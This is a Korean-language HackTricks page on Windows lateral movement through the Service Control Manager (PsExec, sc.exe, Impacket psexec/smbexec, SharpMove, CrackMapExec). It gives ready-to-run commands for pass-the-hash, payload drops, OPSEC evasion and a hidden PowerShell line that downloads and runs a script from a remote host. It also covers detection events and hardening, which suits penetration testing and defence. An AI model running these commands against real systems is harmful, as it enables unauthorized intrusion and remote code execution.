# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>원격 서비스 실행(PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>작동 방식

이 기법은 SMB/RPC를 통해 원격으로 Windows 서비스 제어 관리자(SCM)를 악용해 대상 호스트에서 명령을 실행합니다. 서비스 제어 관리자 원격 프로토콜(SCMR)은 원격 컴퓨터의 Windows 서비스를 구성하고 제어하기 위한 RPC 기반 인터페이스입니다. 충분한 권한이 있으면 운영자는 명령이 포함된 바이너리 경로를 사용하는 서비스를 만들거나 재구성한 다음, 해당 서비스를 시작해 원격으로 명령을 실행할 수 있습니다.<sup>[[5]](#references)</sup> 일반적인 흐름은 다음과 같습니다.

1. SMB/RPC(TCP/445)를 통해 대상에 인증합니다. 파일을 배치하거나 출력을 가져오는 데 해당 공유를 사용하는 변형 기법에서는 ADMIN$ 공유에 접근합니다.
2. 실행 파일을 복사하거나 서비스가 실행할 LOLBAS 명령줄을 지정합니다.
3. 해당 명령 또는 바이너리를 가리키도록 SCM(MS-SCMR over \PIPE\svcctl)을 통해 원격으로 서비스를 만듭니다.
4. 서비스를 시작해 페이로드를 실행하고, 필요하면 명명된 파이프를 통해 stdin/stdout을 캡처합니다.
5. 서비스를 중지하고 정리합니다(서비스와 드롭한 바이너리를 삭제합니다).

Requirements/prereqs:
- 대상의 로컬 관리자(SeCreateServicePrivilege)이거나 대상에서 명시적인 서비스 생성 권한이 있어야 합니다.
- SMB(445)에 연결할 수 있어야 하며 호스트 방화벽에서 원격 서비스 관리가 허용되어야 합니다. 파일을 배치하거나 출력을 가져오는 데 ADMIN$를 사용하는 변형 기법에서는 ADMIN$를 사용할 수 있어야 합니다.
- UAC 원격 제한: 로컬 계정에서는 기본 제공 Administrator 계정을 사용하거나 LocalAccountTokenFilterPolicy=1로 설정하지 않는 한 토큰 필터링으로 인해 네트워크를 통한 관리자 권한이 차단될 수 있습니다.
- Kerberos와 NTLM: 호스트 이름/FQDN을 사용하면 Kerberos가 활성화됩니다. IP로 연결하면 NTLM으로 대체되는 경우가 많으며, 보안이 강화된 환경에서는 차단될 수도 있습니다.

서비스 계정을 지정하지 않으면 `CreateService`는 광범위한 로컬 권한을 가진 `LocalSystem`을 사용합니다. 이 때문에 SCM 실행이 성공하면 영향이 큽니다. UAC나 Microsoft Defender를 본질적으로 비활성화하는 것은 아닙니다. 호출자에게는 여전히 원격 SCM 권한이 필요하며, 엔드포인트 제어 기능은 서비스를 검사하거나 차단할 수 있고 페이로드도 검사하거나 차단할 수 있습니다.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>sc.exe를 통한 수동 ScExec/WinExec

다음은 최소한의 서비스 생성 방법을 보여 줍니다. 서비스 이미지로 드롭한 EXE나 cmd.exe, powershell.exe 같은 LOLBAS를 사용할 수 있습니다.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- 서비스가 아닌 EXE를 시작하면 시간 초과 오류가 발생할 수 있지만 실행은 계속됩니다.
- OPSEC을 더 잘 지키려면 파일을 남기지 않는 명령(cmd /c, powershell -enc)을 사용하거나 드롭한 아티팩트를 삭제하세요.

자세한 단계는 다음에서 확인하세요: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>도구 및 예제

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals의 PsExec.exe

- SMB를 사용해 ADMIN$에 PSEXESVC.exe를 복사하고, 임시 서비스(기본 이름 PSEXESVC)를 설치한 뒤, 명명된 파이프를 통해 I/O를 프록시하는 클래식 관리 도구입니다.
- 사용 예:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- WebDAV를 통해 Sysinternals Live에서 직접 실행할 수 있습니다:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

작전 보안(OPSEC)
- 서비스 설치/제거 이벤트가 남으며(서비스 이름은 -r을 사용하지 않으면 대개 PSEXESVC), 실행 중 C:\Windows\PSEXESVC.exe이 생성됩니다.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (PsExec 유사 도구)

- RemCom과 유사한 서비스를 내장해 사용합니다. ADMIN$를 통해 임시 서비스 바이너리(일반적으로 무작위 이름)를 복사하고, 서비스(기본값은 대개 RemComSvc)를 만든 뒤, 명명된 파이프를 통해 I/O를 프록시합니다.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Kali에서는 Impacket 예제가 `/usr/share/doc/python3-impacket/examples/`에 있을 수 있습니다. 비밀번호를 제공하지 않으면 도구가 입력을 요청합니다. Impacket의 `-k`는 NTLM 대신 Kerberos 인증을 요청하며, 일반적으로 현재 자격 증명 캐시나 제공된 자격 증명을 사용합니다.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

흔적
- C:\Windows\에 임시 EXE가 생성됩니다(무작위 8자 이름). 서비스 이름은 별도로 지정하지 않으면 기본적으로 RemComSvc입니다.

### <span class="translation-source-anchor" id="impacket-smbexecpy-smbexec"></span>Impacket smbexec.py(SMBExec)

- cmd.exe를 실행하는 임시 서비스를 만들고, I/O에 명명된 파이프를 사용합니다. 일반적으로 전체 EXE 페이로드를 복사하지 않으며 명령 실행은 반대화형 방식입니다.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral 및 SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral)(C#)은 서비스 기반 실행을 포함해 여러 측면 이동 방법을 구현합니다.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove)는 SCM 및 서비스 수정/생성을 비롯한 여러 Windows 메커니즘을 통해 인증된 원격 실행을 지원합니다.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- CrackMapExec을 사용해 서로 다른 백엔드(psexec/smbexec/wmiexec)를 통해 실행할 수도 있습니다:

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SharpMove를 사용한 SCMExec

SCM 작업은 `WindowsDebug`라는 서비스를 만들고 원격 호스트에 이미 있는 페이로드를 가리킵니다.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, 탐지 및 흔적

PsExec 유사 기법을 사용할 때 일반적으로 호스트/네트워크에 남는 흔적:
- 대상에서 사용된 관리자 계정에 대해 Security 4624(로그온 유형 3) 및 4672(특수 권한) 이벤트가 기록됩니다.
- Security 5140/5145 파일 공유 및 파일 공유 상세 이벤트에 ADMIN$ 액세스와 서비스 바이너리(예: PSEXESVC.exe 또는 무작위 8자 이름의 .exe)의 생성/쓰기가 표시됩니다.
- 대상의 서비스 설치에 대해 Service Control Manager에서 **System** 7045 이벤트가 기록됩니다. 서비스 이름은 PSEXESVC, RemComSvc 또는 사용자 지정 이름일 수 있습니다(`-r` / `-service-name`). 이는 서비스가 설치되었음을 입증할 뿐, 해당 서비스의 이미지가 실행되었음을 입증하지는 않습니다. 사용 가능한 경우 타임스탬프와 이미지 경로를 프로세스 이벤트 또는 일치하는 서비스 이미지 프리페치 항목과 대조합니다.<sup>[[4]](#references)</sup>
- 서비스 이미지 또는 services.exe에 대한 Sysmon 1(프로세스 생성), 3(네트워크 연결), C:\Windows\의 11(파일 생성), \\.\pipe\psexesvc, \\.\pipe\remcom_*와 같은 파이프 또는 무작위로 생성된 유사한 이름에 대한 17/18(파이프 생성/연결).
- Sysinternals EULA 레지스트리 아티팩트: 운영자 호스트에서 HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1(억제되지 않은 경우).

위협 헌팅 아이디어
- ImagePath에 cmd.exe /c, powershell.exe 또는 TEMP 경로가 포함된 서비스 설치를 경고합니다.
- ParentImage가 C:\Windows\PSEXESVC.exe인 프로세스 생성 또는 LOCAL SYSTEM으로 실행되어 셸을 실행하는 services.exe의 자식 프로세스를 찾아봅니다.
- -stdin/-stdout/-stderr로 끝나는 명명된 파이프 또는 잘 알려진 PsExec 클론 파이프 이름을 표시합니다.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>일반적인 오류 문제 해결
- 서비스 생성 시 액세스 거부(5): 실제 로컬 관리자 권한이 없거나, 로컬 계정에 대한 UAC 원격 제한이 적용되거나, EDR이 서비스 바이너리 경로에서 변조 방지 기능을 적용하고 있을 수 있습니다.
- `The network path was not found (53)` 또는 ADMIN$에 연결할 수 없음: 방화벽이 SMB/RPC를 차단하거나 관리자 공유가 비활성화되어 있습니다.
- Kerberos는 실패하고 NTLM은 차단된 경우: IP가 아닌 호스트 이름/FQDN으로 연결하고, SPN이 올바른지 확인하거나, Impacket 사용 시 티켓과 함께 -k/-no-pass를 지정합니다.
- 서비스 시작 시간 초과가 발생했지만 페이로드가 실행된 경우: 실제 서비스 바이너리가 아니면 예상되는 동작입니다. 출력을 파일에 저장하거나 실시간 I/O에는 smbexec를 사용합니다.

## <span class="translation-source-anchor" id="hardening-notes"></span>보안 강화 참고 사항
- Windows 11 24H2 및 Windows Server 2025에서는 기본적으로 아웃바운드 연결(Windows 11은 인바운드 연결도)에 SMB 서명이 필요합니다. 유효한 자격 증명으로 정식 PsExec를 사용하는 데는 지장이 없지만, 서명되지 않은 SMB 릴레이 악용을 방지하며 서명을 지원하지 않는 장치에 영향을 줄 수 있습니다.<sup>[[2]](#references)</sup>
- 새로운 SMB 클라이언트 NTLM 차단 기능(Windows 11 24H2/Server 2025)은 IP로 연결하거나 Kerberos를 사용하지 않는 서버에 연결할 때 NTLM 폴백을 방지할 수 있습니다. 보안이 강화된 환경에서는 NTLM 기반 PsExec/SMBExec가 작동하지 않습니다. Kerberos(호스트 이름/FQDN)를 사용하거나 정당한 필요가 있는 경우 예외를 구성합니다.<sup>[[2]](#references)</sup>
- 최소 권한 원칙: 로컬 관리자 구성원을 최소화하고, Just-in-Time/Just-Enough Admin을 우선 적용하며, LAPS를 시행하고, 7045 서비스 설치를 모니터링하고 경고를 설정합니다.

## <span class="translation-source-anchor" id="see-also"></span>함께 보기

- WMI 기반 원격 실행(대개 파일리스 방식):

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM 기반 원격 실행:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Windows Server 2025 및 Windows 11의 SMB 보안 강화](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [자격 증명을 이용해 Windows 컴퓨터 장악하기 - 2부(PSExec 및 서비스)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – 시스템 이벤트 로그를 사용하여 예기치 않은 재부팅 문제 해결](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - 서비스 제어 관리자 원격 프로토콜 개요](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - LocalSystem 계정](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - `CreateService` 함수](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
